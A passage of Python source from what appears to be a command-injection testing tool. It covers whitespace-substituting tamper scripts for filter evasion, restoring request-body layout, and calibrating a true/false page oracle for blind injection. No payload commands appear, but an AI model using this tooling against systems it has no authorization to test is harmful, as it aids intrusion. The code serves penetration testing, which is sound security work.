  settings.DASHLESS_LEFTOVER_NOTICE_GIVEN = True
  # Said where the switch that explains it has not already been named.
  if menu.options.interpreter:
    return
  warn_msg = "The '" + settings.DASHLESS_TAMPER + ".py' tamper script does not reach the '-' in '"
  warn_msg += carries.group(0)[:40] + "', so a target that strips it answers this payload as not injectable."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Settle what a tamper script's own mutation to 'WHITESPACES' would be, before anything built off
that list is frozen.

Several whitespace tampers ('space2ifs', 'space2htab', ...) do not rewrite the payload they are
handed at all - they rewrite 'settings.WHITESPACES' as a side effect, so that every payload built
afterwards carries the substitute instead of a plain space. A technique that reads 'WHITESPACES'
before sending its own first payload reads it as it stood before an escalation stage just added the
script - that technique never asks again once it has gone through its own boundaries once, so the
substitute the stage was supposed to try only ends up reaching whichever technique happens to run
after it, in the same pass, by accident. Running the active scripts once against a bare space here,
ahead of that read, settles it there instead - not a real payload, since the scripts this is for do
not look at the one they are given.
"""
def prime_whitespace_tampers():
  if settings.MULTI_ENCODED_PAYLOAD:
    perform_payload_modification(settings.SINGLE_WHITESPACE)


"""
The whitespaces a pass still has to try: a retry adds its own behind the ones already swept, and those
would only send the same payloads again.
"""
def whitespaces_left(technique):
  whitespaces = settings.WHITESPACES
  # Everything else a payload is written with: a pass that changes any of it is sent in full.
  scripts = tuple(_ for _ in settings.MULTI_ENCODED_PAYLOAD if not _.startswith("space2"))
  way = (settings.CHECKING_PARAMETER, settings.INJECTION_PLACE, technique, settings.WEB_ROOT, scripts, settings.CMD_SUB_PREFIX,
         settings.PRINT_WITH_ECHO, settings.REPLACE_VALUE, tuple(settings.SEPARATORS), settings.TARGET_OS, settings.TESTABLE_VALUE)
  left = [_ for _ in whitespaces if way + (_,) not in settings.SWEPT_WHITESPACES]
  settings.SWEPT_WHITESPACES.update(way + (_,) for _ in whitespaces)
  # Swept with every one of them already, the same pass was asked for again.
  return left or whitespaces

"""
Skip parameters when the provided value is empty.
"""
def skip_empty(empty_parameters, http_request_method):
  warn_msg = "Skipped the " + http_request_method
  warn_msg += ('', ' (JSON)')[settings.IS_JSON] + ('', ' (SOAP/XML)')[settings.IS_XML]
  warn_msg += " parameter" + "s"[len(empty_parameters.split(",")) == 1:][::-1]
  warn_msg += " '" + empty_parameters + "' from testing"
  warn_msg += " because you specified testing of only parameter(s) with non-empty value" + "s"[len(empty_parameters.split(",")) == 1:][::-1] + "."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Prints an informational message if a nested JSON structure is detected 
and JSON parameter enumeration has not started yet.
"""
def nested_json_msg(data):
  if not settings.JSON_ENUMERATION_STARTED:
    # Detect nested structure by checking if flattening increases the number of keys
    # An array is read object by object: flattened as a whole, its length alone reads as nesting.
    if any(len(flatten(item)) > len(item) for item in (data if isinstance(data, list) else [data]) if isinstance(item, dict)):
      settings.JSON_ENUMERATION_STARTED = True
      info_msg = "Enumerating parameters due to nested JSON structure."
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))

"""
Pretty-print data as valid JSON using 2-space indentation.
"""
def format_json(data):
  nested_json_msg(data)
  indent, separators, line_ending = settings.JSON_FORMATTING
  # A newline inside a value is written escaped, so every one left is the layout's.
  data = json.dumps(data, indent=indent, ensure_ascii=False, separators=separators).replace(settings.END_LINE.LF, line_ending)
  # A pair is read back as the one character it stands for, so a surrogate left is one alone, which no codec writes: it is put back escaped, as it came.
  return re.sub(u"[\ud800-\udfff]", lambda match: "\\u" + format(ord(match.group(0)), "04x"), data)

"""
Put back the self-closing elements of the body as it was supplied. Each was written out as an empty pair to
be tested, and one nothing was put into goes out self-closing again, with the attributes it has here: the
payload may stand in one of them.
The empty pairs of the data are the empty elements of the body in their order, but for the one under test,
which now holds the payload: it is the one the tag stood in.
"""
def restore_self_closing(data):
  original = settings.USER_DEFINED_POST_DATA
  if not original:
    return data
  elements = re.compile(settings.XML_SELF_CLOSING_REGEX + r"|<([^\s/>]+)([^>]*)></\3>")
  pairs = re.compile(r"<([^\s/>]+)[^>]*></\1>")
  # How each empty element of the body was closed when it was self-closing, none when it was written as a pair.
  written = [match.group(0)[len("<" + match.group(1) + match.group(2)):] if match.group(1) else None for match in elements.finditer(original)]
  if not any(written):
    return data
  found = list(pairs.finditer(data))
  under_test = None
  if len(written) - len(found) == 1:
    tagged = menu.options.data or ""
    if settings.INJECT_TAG not in tagged:
      return data
    under_test = len(pairs.findall(tagged[:tagged.index(settings.INJECT_TAG)]))
  elif len(written) != len(found):
    return data
  for index in reversed(range(len(found))):
    closing = written[index + 1 if under_test is not None and index >= under_test else index]
    if closing:
      opening = found[index].group(0)[:-len("></" + found[index].group(1) + ">")]
      data = data[:found[index].start()] + opening + closing + data[found[index].end():]
  return data

"""
Which recorded boundary sat inside the element under test, where that element was written as an empty pair.

The '><' between '<x>' and '</x>' is a boundary of the body as written, and once the pair holds the
payload it is gone - one boundary short, the layout was not put back at all. The element is found by
its place among the empty elements of the body, the way the self-closing ones are.
"""
def filled_empty_pair(original):
  tagged = menu.options.data or ""
  if not original or settings.INJECT_TAG not in tagged:
    return None
  elements = list(re.finditer(settings.XML_SELF_CLOSING_REGEX + r"|<([^\s/>]+)([^>]*)></\3>", original))
  under_test = len(re.findall(r"<([^\s/>]+)[^>]*></\1>", tagged[:tagged.index(settings.INJECT_TAG)]))
  if under_test >= len(elements) or elements[under_test].group(3) is None:
    return None
  element = elements[under_test]
  inner = element.start() + len("<" + element.group(3) + element.group(4))
  return len([boundary for boundary in re.finditer(r">\s*<", original) if boundary.start() < inner])

"""
Put back the whitespace that sat between the XML tags, which the parameter split replaced.
"""
def restore_xml_layout(data):
  if not settings.IS_XML:
    return data
  data = restore_self_closing(data)
  if not settings.XML_TAG_SEPARATORS:
    return data
  separators = list(settings.XML_TAG_SEPARATORS)
  if len(re.findall(r">\s*<", data)) == len(separators) - 1:
    inner = filled_empty_pair(settings.USER_DEFINED_POST_DATA)
    if inner is not None:
      separators.pop(inner)
  # A payload of its own could add a boundary, and then the recorded layout no longer lines up.
  if len(re.findall(r">\s*<", data)) != len(separators):
    return data
  return re.sub(r">\s*<", lambda match: ">" + separators.pop(0) + "<", data)

"""
A body that is reflowed no longer matches what the target was given, so keep the supplied layout.
"""
def json_formatting(data):
  if settings.END_LINE.LF in data.strip():
    # The indent of the first indented line and the line ending the body is written with.
    indent = re.search(r"\n([ \t]+)\S", data)
    return (indent.group(1) if indent else 2, None, settings.END_LINE.CRLF if settings.END_LINE.CRLF in data else settings.END_LINE.LF)
  # Read from the separators alone: a ', ' inside a string is part of a value, not of the layout.
  layout = re.sub(r'"(?:[^"\\]|\\.)*"', '""', data)
  return (None, (", ", ": ") if ", " in layout else (",", ":"), settings.END_LINE.LF)

"""
A repeated key cannot survive being parsed into an object, so warn rather than drop one quietly.
"""
def warn_on_duplicate_json_keys(data):
  if settings.DUPLICATE_JSON_KEYS_WARNED:
    return
  duplicates = set()
  # A key is repeated where one object writes it twice: the same name in two objects is two parameters.
  def _hook(pairs):
    seen = set()
    for name, _ in pairs:
      if name in seen:
        duplicates.add(name)
      seen.add(name)
    return OrderedDict(pairs)
  try:
    json.loads(data, object_pairs_hook=_hook)
  except Exception:
    return
  if duplicates:
    settings.DUPLICATE_JSON_KEYS_WARNED = True
    warn_msg = "The provided JSON data repeats the key" + "s"[len(duplicates) == 1:] + " '" + "', '".join(sorted(duplicates))
    warn_msg += "'. Every occurrence is sent as written, and only the last of each is tested."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
The JSON body of a request.
"""
def json_data(data):
  # Handed back as it came in: the body already is the user's own, with the payload put in its place, and writing it out again from what a parse made of it changes what was not under test - an object read as a list, a number spelled another way, a repeated key dropped.
  return data

"""
No parameter(s) found for testing.
"""
def no_parameters_found():
  err_msg = "No parameter(s) found for testing in the provided data "
  err_msg += "(e.g. GET parameter 'id' in 'www.site.com/index.php?id=1'). "
  if not menu.options.crawldepth:
    err_msg += "Re-run with '--crawl=2'."
  settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
  raise SystemExit(settings.EXIT_FAILURE)

"""
Check if the provided value is empty.
"""
def is_empty(multi_parameters, http_request_method):
  all_empty = False
  empty_parameters = []
  multi_params = [s for s in multi_parameters]
  if settings.IS_JSON:
    try:
      multi_params = flatten(json.loads(','.join(multi_params), object_pairs_hook=OrderedDict)) if is_JSON_check(','.join(multi_params)) else multi_params
    except ValueError as err_msg:
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
  for empty in multi_params:
    try:
      if settings.IS_JSON:
        try:
          if len(str(multi_params[empty])) == 0 :
            empty_parameters.append(empty)
        except TypeError:
          pass
      elif settings.IS_XML:
        if re.findall(r'>(.*)<', empty)[0] == "" or \
           re.findall(r'>(.*)<', empty)[0] == settings.SINGLE_WHITESPACE:
          empty_parameters.append(re.findall(r'</(.*)>', empty)[0])
      else:
        # What follows the first '=' is the value, however many more it holds: read to the next
        # one instead and a value that starts with one reads as no value at all.
        name, separator, value = empty.partition("=")
        if separator and len(value) == 0:
          empty_parameters.append(name)
    except IndexError:
      pass

  if len(empty_parameters) == len(multi_parameters):
    all_empty = True

  empty_parameters = ", ".join(empty_parameters)
  if len(empty_parameters) > 0:
    if menu.options.skip_empty:
      skip_empty(empty_parameters, http_request_method)
      if all_empty:
        return all_empty
      else:
        return False
    else:
      warn_msg = "The provided value" + "s"[len(empty_parameters.split(",")) == 1:][::-1]
      warn_msg += " for " + http_request_method
      warn_msg += ('', ' (JSON)')[settings.IS_JSON] + ('', ' (SOAP/XML)')[settings.IS_XML]
      warn_msg += " parameter" + "s"[len(empty_parameters.split(",")) == 1:][::-1]
      warn_msg += " '" + empty_parameters + "'"
      warn_msg += (' are ', ' is ')[len(empty_parameters.split(",")) == 1] + "empty. "
      warn_msg += "Use only valid values, so " + settings.APPLICATION
      warn_msg += " can run properly."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      return False

"""
A payload as it is written inside a document's string, which quotes the way a JSON string does.
"""
def graphql_escape_payload(payload):
  return payload.replace("\\", "\\\\").replace("\"", "\\\"")

"""
Whether the run was given a way to tell a true answer from a false one off the page itself.
"""
def boolean_oracle_given():
  return any((menu.options.string, menu.options.not_string, menu.options.regexp, menu.options.code))

"""
How alike two pages are with the order of their text counted.

The first argument is the page the oracle was taught on and the second is the response, and that order
matters: 'difflib' decides what to treat as junk from the SECOND sequence, and with the two the other way
round a page with a block added ahead of its content measured 0.03 against one it resembled at 0.89.
In this order the figure agrees with the accurate one to within 0.05 on every case measured.
Costs under 10 ms for pages up to 20000 characters, and is asked only of a response the cheap measure
finds less alike than a repeat of an answer would be.
"""
def _ordered_ratio(first, second):
  return difflib.SequenceMatcher(None, first, second).ratio()

"""
A stretch of one page that the other page does not hold, around a place the two disagree on.

Grown outwards from the difference until it is at least 'BOOLEAN_MARKER_MIN' characters, is not found in the other page and is found
once in its own - a word as short as 'up' is inside 'upstream', and a marker that is inside other text names nothing.
"""
def _unique_window(page, start, end, other):
  for margin in settings.BOOLEAN_MARKER_MARGINS:
    window = page[max(0, start - margin):end + margin]
    if len(window.strip()) < settings.BOOLEAN_MARKER_MIN or len(window) > settings.BOOLEAN_MARKER_MAX:
      continue
    if window not in other and page.count(window) == 1:
      return window
  return None

"""
What each calibration page says that the other does not, as text a later response can be asked for.

Taken once, where the two pages are calibrated: a response that gained or lost content around the answer (a notice, a banner, a list of another
length) still carries one answer's text and not the other's, where its overall likeness to either page moves with the size of what changed. Only
differences that give a unique window on both sides are kept; a page with none, with too many, or too large to compare has no markers and is
read by likeness alone.
"""
def boolean_markers(true_page, false_page, segments_max=None):
  if not true_page or not false_page:
    return [], []
  # What the two pages share at the start and at the end is not where they disagree, so only what lies between is compared: the cost
  # follows the stretch the answer lives in and not the size of the page.
  limit = min(len(true_page), len(false_page))
  head = 0
  while head < limit and true_page[head] == false_page[head]:
    head += 1
  tail = 0
  while tail < limit - head and true_page[-1 - tail] == false_page[-1 - tail]:
    tail += 1
  true_middle, false_middle = true_page[head:len(true_page) - tail], false_page[head:len(false_page) - tail]
  if max(len(true_middle), len(false_middle)) > settings.BOOLEAN_FULL_COMPARE_MAX:
    return [], []
  try:
    segments = [_ for _ in difflib.SequenceMatcher(None, true_middle, false_middle, autojunk=False).get_opcodes() if _[0] != "equal"]
  except (MemoryError, TypeError, ValueError):
    return [], []
  if not segments or len(segments) > (segments_max or settings.BOOLEAN_MARKER_SEGMENTS):
    return [], []
  true_markers, false_markers = [], []
  for _, i1, i2, j1, j2 in segments:
    on_true = _unique_window(true_page, head + i1, head + i2, false_page)
    on_false = _unique_window(false_page, head + j1, head + j2, true_page)
    if on_true is not None and on_false is not None:
      true_markers.append(on_true)
      false_markers.append(on_false)
  return true_markers, false_markers

"""
Whether the page says the injected condition held.

The answer a target gives where it branches on the command rather than printing what it returned -
the page it renders, or the status it answers with, stands in for the output a blind sink withholds.
"""
def boolean_oracle(page, code=None, page_length=None, headers=None):
  """
  Read against the headers as well as the body, the way the reference for this reads it: what tells
  a true answer from a false one is as often something the application set in a header - a cookie
  it drops, a location it redirects to, a length it reports - as anything it rendered, and a body
  read on its own never sees it. The pattern is matched the way that one matches it too, without
  regard to case and with '^' and '$' reading the lines of the answer rather than the whole of it.
  """
  answered = page or ""
  if headers:
    try:
      answered = "".join(str(line) for line in headers.headers) + answered
    except AttributeError:
      answered = str(headers) + answered
  if menu.options.string:
    return menu.options.string in answered
  if menu.options.not_string:
    return menu.options.not_string not in answered
  if menu.options.regexp:
    try:
      return bool(re.search(menu.options.regexp, answered, re.IGNORECASE | re.MULTILINE))
    except re.error:
      return None
  if menu.options.code is not None:
    return str(code) == str(menu.options.code)
  """
  '--lengths' asked for by name, or 'page_length' handed in because there was no body to read at
  all ('--null-connection') - either way, a length and nothing else is what there is to bisect on.
  """
  if menu.options.lengths or page_length is not None:
    if settings.BOOLEAN_TRUE_LENGTH is None or settings.BOOLEAN_FALSE_LENGTH is None:
      return None
    if page_length is None:
      page_length = len(page) if page is not None else None
    if page_length is None or settings.BOOLEAN_TRUE_LENGTH == settings.BOOLEAN_FALSE_LENGTH:
      return None
    to_true = abs(page_length - settings.BOOLEAN_TRUE_LENGTH)
    to_false = abs(page_length - settings.BOOLEAN_FALSE_LENGTH)
    if to_true == to_false:
      return None
    return to_true < to_false
  # Nothing was named, so the answer is read against the two pages a known question came back with:
  # whichever of them this response is closer to is the answer it carries. Calibrated rather than
  # compared to a threshold, because what a condition changes can be a couple of characters of a
  # page that is otherwise thousands - a difference no ratio of the whole would notice.
  if settings.BOOLEAN_TRUE_PAGE is None or settings.BOOLEAN_FALSE_PAGE is None or page is None:
    return None
  current = comparable_page(page)
  to_true = page_ratio(settings.BOOLEAN_TRUE_PAGE, current)
  to_false = page_ratio(settings.BOOLEAN_FALSE_PAGE, current)
  if to_true == to_false:
    return None
  """
  A page that is neither answer is no answer.

  Nearest-page reading always names a side, and a response that resembles neither - a maintenance page,
  an interstitial, a truncated body - is then taken for a yes or a no and bisected on. The two pages
  calibration was taught on say how alike two real answers are; a response much less like either than they
  are like each other is not one of them. Read as no answer, it is asked again and, if it stays, marked
  as unresolved rather than counted.
  """
  shared = settings.BOOLEAN_PAGES_SHARED
  best = max(to_true, to_false)
  if shared is not None and best < shared * settings.BOOLEAN_ABSTAIN_FACTOR:
    return None
  """
  The cheap measure counts which characters two pages share and not where, so a short foreign page made of
  the same letters (a gateway error, a block notice) can still pass it. Where the page is small enough for
  the order-aware measure to cost nothing, a response that is not a near repeat of an answer is put to it.
  """
  shared_full = settings.BOOLEAN_PAGES_SHARED_FULL
  if shared_full is not None and best < settings.BOOLEAN_SUSPECT_RATIO and len(current) <= settings.BOOLEAN_FULL_COMPARE_MAX:
    best_full = max(_ordered_ratio(settings.BOOLEAN_TRUE_PAGE, current), _ordered_ratio(settings.BOOLEAN_FALSE_PAGE, current))
    if best_full < shared_full * settings.BOOLEAN_ABSTAIN_FACTOR:
      return None
  """
  Which answer's own text the response carries, where calibration found some.

  A response that gained or lost content leans, by overall likeness, to the longer of the two pages; the text only one
  answer says does not move with that. Neither or both is left to the reading below.
  """
  true_markers, false_markers = settings.BOOLEAN_TRUE_MARKERS, settings.BOOLEAN_FALSE_MARKERS
  if true_markers and false_markers:
    has_true = all(marker in current for marker in true_markers)
    has_false = all(marker in current for marker in false_markers)
    if has_true != has_false:
      return has_true
  elif true_markers or false_markers:
    # Kept on one side only, where the other answer prints nothing of its own that survives rewording: that side is read by its presence.
    return all(marker in current for marker in true_markers) if true_markers else not all(marker in current for marker in false_markers)
  elif shared_full is not None and len(current) <= settings.BOOLEAN_FULL_COMPARE_MAX:
    # No text to ask for: the likeness that counts the order of the text, which a longer page does not favour.
    order_true = _ordered_ratio(settings.BOOLEAN_TRUE_PAGE, current)
    order_false = _ordered_ratio(settings.BOOLEAN_FALSE_PAGE, current)
    if order_true != order_false:
      return order_true > order_false
  return to_true > to_false

"""
Learn what a yes and a no look like on this target, from two questions whose answers are known.

False where the two are indistinguishable: a page that reads the same either way carries no answer,
and everything bisected on it would be noise.
"""
"""
Said once, where the two answers differ by their HTTP status alone: the page comparison does not read a
status, as the reference's does not unless it is named, so the run is pointed at '--code' rather than
left to report the parameter not injectable without saying why. Not where either status is one a
protection answers with - a blocked request is not an answer.
"""
def status_only_hint(code_true, code_false):
  if settings.STATUS_ONLY_HINT_GIVEN or None in (code_true, code_false) or str(code_true) == str(code_false):
    return
  if any(str(_) in settings.WAF_BLOCK_HTTP_CODES for _ in (code_true, code_false)):
    return
  settings.STATUS_ONLY_HINT_GIVEN = True
  warn_msg = "The true and false answers differ only by their HTTP status code ('" + str(code_true) + "' and '"
  warn_msg += str(code_false) + "'), which the page comparison does not read. Re-run with '--code=" + str(code_true) + "' to read the status."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

def calibrate_boolean_oracle(page_true, page_false, code_true=None, code_false=None):
  settings.BOOLEAN_TRUE_PAGE = settings.BOOLEAN_FALSE_PAGE = None
  settings.BOOLEAN_PAGES_SHARED = settings.BOOLEAN_PAGES_SHARED_FULL = None
  settings.BOOLEAN_TRUE_MARKERS, settings.BOOLEAN_FALSE_MARKERS = [], []
  settings.BOOLEAN_TRUE_RAW = settings.BOOLEAN_FALSE_RAW = None
  settings.BOOLEAN_TRUE_LENGTH = settings.BOOLEAN_FALSE_LENGTH = None
  settings.BOOLEAN_TRUE_CODE, settings.BOOLEAN_FALSE_CODE = code_true, code_false
  if page_true is None or page_false is None:
    status_only_hint(code_true, code_false)
    return False
  # Worth paying a fresh connection per request for '--null-connection' only past a minimum size -
  # settled once, off the page this run actually has, rather than assumed.
  if settings.NULL_CONNECTION_WORTHWHILE is None:
    settings.NULL_CONNECTION_WORTHWHILE = len(page_true) >= settings.NULL_CONNECTION_MIN_LENGTH
  true_page, false_page = comparable_page(page_true), comparable_page(page_false)
  """
  Read as a length once the target's own moving parts are out of it.

  A length is a length whichever bytes it counts, so the pages themselves are measured as they came
  back - but whether that length says anything is another question. A target printing something of
  its own that varies in width, a timing or a counter, is a different number of bytes long on two
  identical requests, and a difference read off that is the page moving rather than the question
  being answered: taken for an answer, any boundary at all is confirmed on the strength of it.
  """
  true_length, false_length = len(page_true), len(page_false)
  lengths_distinguish = true_length != false_length and len(true_page) != len(false_page)
  if lengths_distinguish:
    settings.BOOLEAN_TRUE_LENGTH, settings.BOOLEAN_FALSE_LENGTH = true_length, false_length
  if not true_page or true_page == false_page:
    # Content alone cannot tell the two apart - length still might, and is reported precisely
    # because it is the only one of the two that just did. Only where a length is what gets read: otherwise
    # the oracle has no pages to compare, answers nothing to every question, and the finding is lost quietly.
    read_by_length = lengths_distinguish and bool(menu.options.lengths or menu.options.null_connection)
    if not read_by_length:
      status_only_hint(code_true, code_false)
    return read_by_length
  """
  A page that is a plain shell error on both questions is not two answers - it is one error, with
  this run's own calibration digits echoed back inside it. A filter that corrupts the payload before
  a shell ever sees it still leaves the random marker's length (6 vs. 7) sitting in the "command not
  found" text the shell quotes it in, which tells the two pages apart without either command having
  actually run. Normalizing the digits out of each error catches exactly that case, without touching
  a real difference in wording a target's own interpreter would give for two different questions.
  """
  true_error, false_error = extract_error_message(page_true), extract_error_message(page_false)
  if true_error is not None and false_error is not None:
    normalized = lambda text: re.sub(r"\d+", "#", text)
    if normalized(true_error) == normalized(false_error):
      return False
  settings.BOOLEAN_TRUE_PAGE, settings.BOOLEAN_FALSE_PAGE = true_page, false_page
  settings.BOOLEAN_PAGES_SHARED = page_ratio(true_page, false_page)
  if max(len(true_page), len(false_page)) <= settings.BOOLEAN_FULL_COMPARE_MAX:
    settings.BOOLEAN_PAGES_SHARED_FULL = _ordered_ratio(true_page, false_page)
  settings.BOOLEAN_TRUE_MARKERS, settings.BOOLEAN_FALSE_MARKERS = boolean_markers(true_page, false_page)
  settings.BOOLEAN_TRUE_RAW, settings.BOOLEAN_FALSE_RAW = page_true, page_false
  return True

"""
Whether the two calibrated answers come back the same way when asked with other text, keeping only
what they do: a region that follows the text of the question (a hash or an avatar of the value, a
token) is not an answer, and a page whose every difference is one of those has no answer to read.
"""
def answers_survive_rewording(page_true, page_false):
  # An oracle the user named is read as named, and one read by length alone has no page text to reword.
  if boolean_oracle_given() or settings.BOOLEAN_TRUE_PAGE is None or settings.BOOLEAN_FALSE_PAGE is None:
    return True
  if page_true is None or page_false is None:
    return False
  true_again, false_again = comparable_page(page_true), comparable_page(page_false)
  # The same two pages again: nothing on them follows the question's text.
  if true_again == settings.BOOLEAN_TRUE_PAGE and false_again == settings.BOOLEAN_FALSE_PAGE:
    return True
  # Weighed region by region, past the usual limit: a digest beside the answer splits into many small differences.
  true_markers, false_markers = boolean_markers(settings.BOOLEAN_TRUE_PAGE, settings.BOOLEAN_FALSE_PAGE, settings.BOOLEAN_REWORDED_SEGMENTS)
  kept = [(on_true, on_false) for on_true, on_false in zip(true_markers, false_markers)
          if on_true in true_again and on_true not in false_again and on_false in false_again and on_false not in true_again]
  if not kept:
    # No pair came back, but a whole line one answer prints and the other does not may still: an answer on its own line beside a digest.
    kept_true = _lines_kept(settings.BOOLEAN_TRUE_PAGE, settings.BOOLEAN_FALSE_PAGE, true_again, false_again)
    kept_false = _lines_kept(settings.BOOLEAN_FALSE_PAGE, settings.BOOLEAN_TRUE_PAGE, false_again, true_again)
    if not kept_true and not kept_false:
      return False
    settings.BOOLEAN_TRUE_MARKERS, settings.BOOLEAN_FALSE_MARKERS = kept_true, kept_false
    return True
  settings.BOOLEAN_TRUE_MARKERS = [_[0] for _ in kept]
  settings.BOOLEAN_FALSE_MARKERS = [_[1] for _ in kept]
  return True

# The lines, read between their line breaks, that one calibrated answer has and the other has not, kept where the reworded pair gives them back the same way.
def _lines_kept(page, other, again, other_again):
  lines = ["\n" + _ + "\n" for _ in page.split("\n")[1:-1] if _.strip()]
  return [_ for _ in lines if _ not in other and _ in again and _ not in other_again]

"""
What a finding's oracle looked like when it was confirmed, kept under the finding's own key.

The calibration lives in settings, so whatever calibrates - or fails to - after it overwrites it, and
what is read later, at quit(), would then be read against another parameter's pages.
"""
def remember_oracle(key):
  settings.ORACLE_STATES[key] = (settings.BOOLEAN_TRUE_PAGE, settings.BOOLEAN_FALSE_PAGE,
                                 settings.BOOLEAN_TRUE_RAW, settings.BOOLEAN_FALSE_RAW,
                                 settings.BOOLEAN_TRUE_LENGTH, settings.BOOLEAN_FALSE_LENGTH,
                                 settings.BOOLEAN_TRUE_CODE, settings.BOOLEAN_FALSE_CODE,
                                 settings.BOOLEAN_PRINTED_STATE, list(settings.DYNAMIC_MARKINGS),
                                 settings.BOOLEAN_PAGES_SHARED, settings.BOOLEAN_PAGES_SHARED_FULL,
                                 list(settings.BOOLEAN_TRUE_MARKERS), list(settings.BOOLEAN_FALSE_MARKERS))

"""
Put a finding's own oracle back before anything is read through it - once per retrieval, from the
thread that starts it, so the workers it fans out to only ever read it.
"""
def restore_oracle(key):
  state = settings.ORACLE_STATES.get(key)
  if state is None:
    return
  settings.BOOLEAN_TRUE_PAGE, settings.BOOLEAN_FALSE_PAGE = state[0], state[1]
  settings.BOOLEAN_TRUE_RAW, settings.BOOLEAN_FALSE_RAW = state[2], state[3]
  settings.BOOLEAN_TRUE_LENGTH, settings.BOOLEAN_FALSE_LENGTH = state[4], state[5]
  settings.BOOLEAN_TRUE_CODE, settings.BOOLEAN_FALSE_CODE = state[6], state[7]
  settings.BOOLEAN_PRINTED_STATE = state[8]
  settings.DYNAMIC_MARKINGS = list(state[9])
  settings.BOOLEAN_PAGES_SHARED = state[10] if len(state) > 10 else None
  settings.BOOLEAN_PAGES_SHARED_FULL = state[11] if len(state) > 11 else None
  settings.BOOLEAN_TRUE_MARKERS = list(state[12]) if len(state) > 12 else []
  settings.BOOLEAN_FALSE_MARKERS = list(state[13]) if len(state) > 13 else []

"""
Text one answer carries and the other does not, quoted back as the option that would name it.

Worked out from the two pages a known question came back with, so that a finding made by calibration
can be reached again without it - the next run is told what a true answer looks like instead of
having to learn it. Where the two answers differ by a word that also appears elsewhere on the page,
the word alone would match either of them, so it is grown outwards into the text around it until it
is text only that answer carries: 'up' is on both pages, 'Host is up' on one.

Nothing is offered where the difference is not the target's to make: a payload that prints its own
marker is answered by a word this run invented, which would mean nothing to the next one.
"""
def inferred_boolean_oracle():
  if settings.BOOLEAN_PRINTED_STATE:
    return ""
  true_raw, false_raw = settings.BOOLEAN_TRUE_RAW, settings.BOOLEAN_FALSE_RAW
  if not true_raw or not false_raw:
    return ""

  # The shortest window around the difference that the other answer has no copy of.
  def unique_around(page, other, start, end):
    for margin in settings.BOOLEAN_STRING_HINT_MARGINS:
      low, high = max(0, start - margin), min(len(page), end + margin)
      # A window that opens inside a tag is snapped back to the start of it, so what is quoted does
      # not begin with half an element.
      reach = max(0, low - settings.BOOLEAN_STRING_HINT_MAXLEN)
      opened = page.rfind("<", reach, low)
      if opened > page.rfind(">", reach, low):
        low = opened
      head, tail = page[low:start], page[start:high]
      """
      The markup around a difference is often the difference.

      A scenario page that lists its own source carries both branches as text, so the words alone
      are on both answers and only the rendered one is wrapped in its tag. The window is therefore
      quoted as it stands first, and only cut back to the words inside it when that is not enough.
      """
      shapes = [head + tail]
      if ">" in head or "<" in tail:
        shapes.append((head.rsplit(">", 1)[1] if ">" in head else head) +
                      (tail.split("<", 1)[0] if "<" in tail else tail))
      for shape in shapes:
        candidate = shape.strip().split(settings.END_LINE.LF)[0].strip(" \"'\t\r")
        candidate = candidate[:settings.BOOLEAN_STRING_HINT_MAXLEN].strip()
        if len(candidate) < 2 or not candidate.isprintable():
          continue
        if candidate in other or candidate not in page:
          continue
        return candidate
    return ""

  # A status code that differs is the cheapest answer of all, and the one least likely to move.
  true_code, false_code = settings.BOOLEAN_TRUE_CODE, settings.BOOLEAN_FALSE_CODE
  if true_code and false_code and str(true_code) != str(false_code) and str(true_code) not in settings.WAF_BLOCK_HTTP_CODES:
    return "--code=" + str(true_code)

  # What the page shows, before anything with markup in it: a line of it reads as something a person
  # looking at the page would point at, and a single word of it survives a target that renders the
  # same answer a little differently.
  def lines(page):
    return set(filtered_page_content(page, split=settings.END_LINE.LF).split(settings.END_LINE.LF))

  def words(page):
    return set(filtered_page_content(page).split())

  """
  Where the two answers actually part company, as spans of each page.

  A page is not only its answer: a run that took a moment longer, a counter, a length printed in a
  corner will all differ between two requests without saying anything about what was asked. Text is
  only worth quoting when it sits where the answer changed, so a candidate has to overlap one of
  these to count - otherwise the page's own furniture can stand in for the answer and be offered as
  the way to recognise it.
  """
  opcodes = [_ for _ in difflib.SequenceMatcher(None, false_raw, true_raw).get_opcodes() if _[0] != "equal"]
  changed_true = [(j1, j2) for _, _, _, j1, j2 in opcodes]
  changed_false = [(i1, i2) for _, i1, i2, _, _ in opcodes]

  def overlaps_change(candidate, page, regions):
    at = page.find(candidate)
    while at != -1:
      if any(at < high and low < at + len(candidate) for low, high in regions):
        return True
      at = page.find(candidate, at + 1)
    return False

  """
  The page's own moving parts are not an answer either.

  Sitting where the two answers differ is not enough on its own: a target that prints something of
  its own that moves - a timing, a counter, a clock - differs there between two identical requests
  as well, so that text lands in the difference without having anything to do with what was asked.
  Those regions were measured from two samples of the same request before any of this, and taken
  out of the comparison every other reading is made through; read through it here too, text that is
  only the page moving is gone, and what is offered is what the answer actually changed.
  """
  true_steady, false_steady = remove_dynamic_content(true_raw), remove_dynamic_content(false_raw)

  def usable(candidate, page, other, regions, steady):
    candidate = candidate.strip()
    return (candidate and candidate in page and candidate not in other
            and overlaps_change(candidate, page, regions)
            and candidate in steady)

  # A line is offered only where the true answer reads like the page without a payload and the false one does not.
  baseline = settings.STAND_IN_PAGE if settings.TESTABLE_VALUE_OPTIMIZED and settings.STAND_IN_PAGE_FOR == settings.TESTABLE_VALUE else settings.ORIGINAL_PAGE
  reads_as_original = bool(baseline) and comparable_page(baseline) == comparable_page(true_raw) != comparable_page(false_raw)

  # A sentence first, being the one worth reading back; then a single word.
  for pattern, sentence, extract in ((r"\A[\w.,! ]+\Z", True, lines), (r"\A\w{2,}\Z", False, words)):
    if sentence and not reads_as_original:
      continue
    only = extract(true_raw) - extract(false_raw)
    for candidate in sorted((_.strip() for _ in only if _.strip()), key=len):
      if not re.match(pattern, candidate):
        continue
      if sentence and not (settings.SINGLE_WHITESPACE in candidate and len(candidate) > settings.CANDIDATE_SENTENCE_MIN_LENGTH):
        continue
      if usable(candidate, true_raw, false_raw, changed_true, true_steady):
        return "--string=" + quoted_value(candidate)

  for candidate in sorted((_.strip() for _ in words(false_raw) - words(true_raw) if _.strip()), key=len):
